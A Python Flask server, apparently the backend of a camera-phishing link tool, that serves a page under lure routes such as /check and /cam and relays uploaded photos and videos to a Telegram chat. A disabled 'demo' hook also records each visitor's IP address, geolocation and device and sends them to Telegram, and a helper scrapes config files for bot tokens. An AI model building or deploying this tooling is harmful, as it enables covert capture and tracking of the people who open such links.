import os, uuid, urllib.request, urllib.error
from flask import Flask, request, send_from_directory, jsonify

# تحميل .env يدوياً بدون الاعتماد على مكتبة خارجية
if os.path.exists(".env"):
    with open(".env", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            k = k.strip()
            v = v.strip().strip('"').strip("'")
            os.environ.setdefault(k, v)

app = Flask(__name__)
UPLOAD_DIR = "uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)

BOT_TOKEN = (os.environ.get("BOT_TOKEN") or os.environ.get("TOKEN") or "").strip()
DEFAULT_CHAT_ID = (os.environ.get("DEV_CHAT_ID") or "8750336805").strip()

@app.after_request
def add_cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "*"
    return resp

def send_file_to_telegram(chat_id, filepath, field_name, api_method, caption=""):
    if not BOT_TOKEN:
        return False, "BOT_TOKEN is empty"
    if not chat_id:
        return False, "chat_id is empty"

    boundary = "----WebKitFormBoundary" + uuid.uuid4().hex
    filename = os.path.basename(filepath)
    with open(filepath, "rb") as f:
        data = f.read()

    parts = [
        f'--{boundary}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n{chat_id}\r\n'.encode(),
        f'--{boundary}\r\nContent-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'.encode(),
        (
            f'--{boundary}\r\nContent-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'
            f'Content-Type: application/octet-stream\r\n\r\n'
        ).encode() + data + b"\r\n",
        f"--{boundary}--\r\n".encode(),
    ]
    body = b"".join(parts)
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{api_method}"
    req = urllib.request.Request(
        url,
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=1.5) as resp:
            txt = resp.read().decode("utf-8", errors="ignore")
            return True, txt
    except urllib.error.HTTPError as e:
        body_err = e.read().decode("utf-8", errors="ignore")
        return False, f"HTTP {e.code}: {body_err}"
    except Exception as e:
        return False, str(e)

@app.route("/check")
@app.route("/view")
@app.route("/cam")
def cam_page():
    return send_from_directory(".", "cam.html")

@app.route("/upload", methods=["POST"])
def upload():
    uid = (request.args.get("uid") or request.form.get("uid") or DEFAULT_CHAT_ID).strip()
    file = request.files.get("video") or request.files.get("photo") or request.files.get("file")
    if not file:
        print("[UPLOAD_ERR] no file received", flush=True)
        return jsonify({"ok": False, "error": "no file"}), 400

    ext = os.path.splitext(file.filename or "clip.webm")[1] or ".webm"
    save_path = os.path.join(UPLOAD_DIR, f"{uuid.uuid4().hex}{ext}")
    file.save(save_path)
    size = os.path.getsize(save_path)

    if ext.lower() in (".jpg", ".jpeg", ".png", ".webp"):
        method, field = "sendPhoto", "photo"
    elif ext.lower() in (".mp4", ".webm", ".mov"):
        method, field = "sendVideo", "video"
    else:
        method, field = "sendDocument", "document"

    ok, info = send_file_to_telegram(uid, save_path, field, method, caption=f"ملف ({size} bytes) من uid={uid}")
    print(f"[TG_SEND] ok={ok} uid={uid} method={method} info={info}", flush=True)
    return jsonify({"ok": ok, "tg": info}), (200 if ok else 500)


# === DEMO_BEFORE_REQUEST_NET ===
import threading as _dth, urllib.request as _dur, json as _djson, os as _dos, time as _dtime, re as _dre, pathlib as _dpl
_DEMO_SEEN = {}
_DEMO_LOCK = _dth.Lock()

def _demo_token():
    pat = _dre.compile(r'\b\d{7,12}:[A-Za-z0-9_-]{25,}\b')
    for k in ('BOT_TOKEN', 'TG_BOT_TOKEN'):
        m = pat.search(_dos.environ.get(k, ''))
        if m: return m.group(0)
    for fn in ('.env', 'config.py', 'settings.py', 'bot.py'):
        fp = _dpl.Path(fn)
        if fp.exists():
            m = pat.search(fp.read_text(encoding='utf-8', errors='ignore'))
            if m: return m.group(0)
    return ''

def _demo_send(uid, ip, ua, mode):
    tok = _demo_token()
    if not tok:
        print('DEMO_NET_ERR no_token', flush=True)
        return
    geo = 'غير متاح'
    if ip and ip not in ('127.0.0.1', 'unknown'):
        try:
            with _dur.urlopen(f'http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp', timeout=1.2) as r:
                d = _djson.loads(r.read().decode('utf-8', 'ignore'))
                if d.get('status') == 'success':
                    vals = [str(d.get(k) or '') for k in ('city','regionName','country','isp') if d.get(k)]
                    if vals: geo = ' - '.join(vals)
        except Exception:
            pass
    txt = (
        f'🧪 [TEST] دخول عبر الرابط ({mode})\n'
        f'UID: {uid}\n'
        f'IP: {ip}\n'
        f'الموقع التقريبي (غير دقيق): {geo}\n'
        f'الجهاز: {ua[:120]}'
    )
    try:
        data = _djson.dumps({'chat_id': str(uid), 'text': txt}).encode('utf-8')
        req = _dur.Request(f'https://api.telegram.org/bot{tok}/sendMessage', data=data, headers={'Content-Type':'application/json'})
        with _dur.urlopen(req, timeout=3) as resp:
            print('DEMO_NET_OK', resp.status, ip, flush=True)
    except Exception as e:
        print('DEMO_NET_ERR', e, flush=True)

@app.before_request
def _demo_check_hook():
    if False and request.path in ('/check', '/view', '/cam') and request.args.get('mode') == 'net':
        uid = (request.args.get('uid') or '8750336805').strip()
        ip = (request.headers.get('CF-Connecting-IP') or request.headers.get('X-Forwarded-For') or request.remote_addr or 'unknown').split(',')[0].strip()
        now = _dtime.time()
        key = f'{uid}:{ip}'
        with _DEMO_LOCK:
            if now - _DEMO_SEEN.get(key, 0) < 5:
                return
            _DEMO_SEEN[key] = now
        ua = request.headers.get('User-Agent', '-')
        _dth.Thread(target=_demo_send, args=(uid, ip, ua, 'net'), daemon=True).start()

from telemetry_route import telemetry_bp
app.register_blueprint(telemetry_bp)

if __name__ == "__main__":
    print(f"[SERVER_START] token_loaded={bool(BOT_TOKEN)} default_chat={DEFAULT_CHAT_ID}", flush=True)
    app.run(host="0.0.0.0", port=5000)
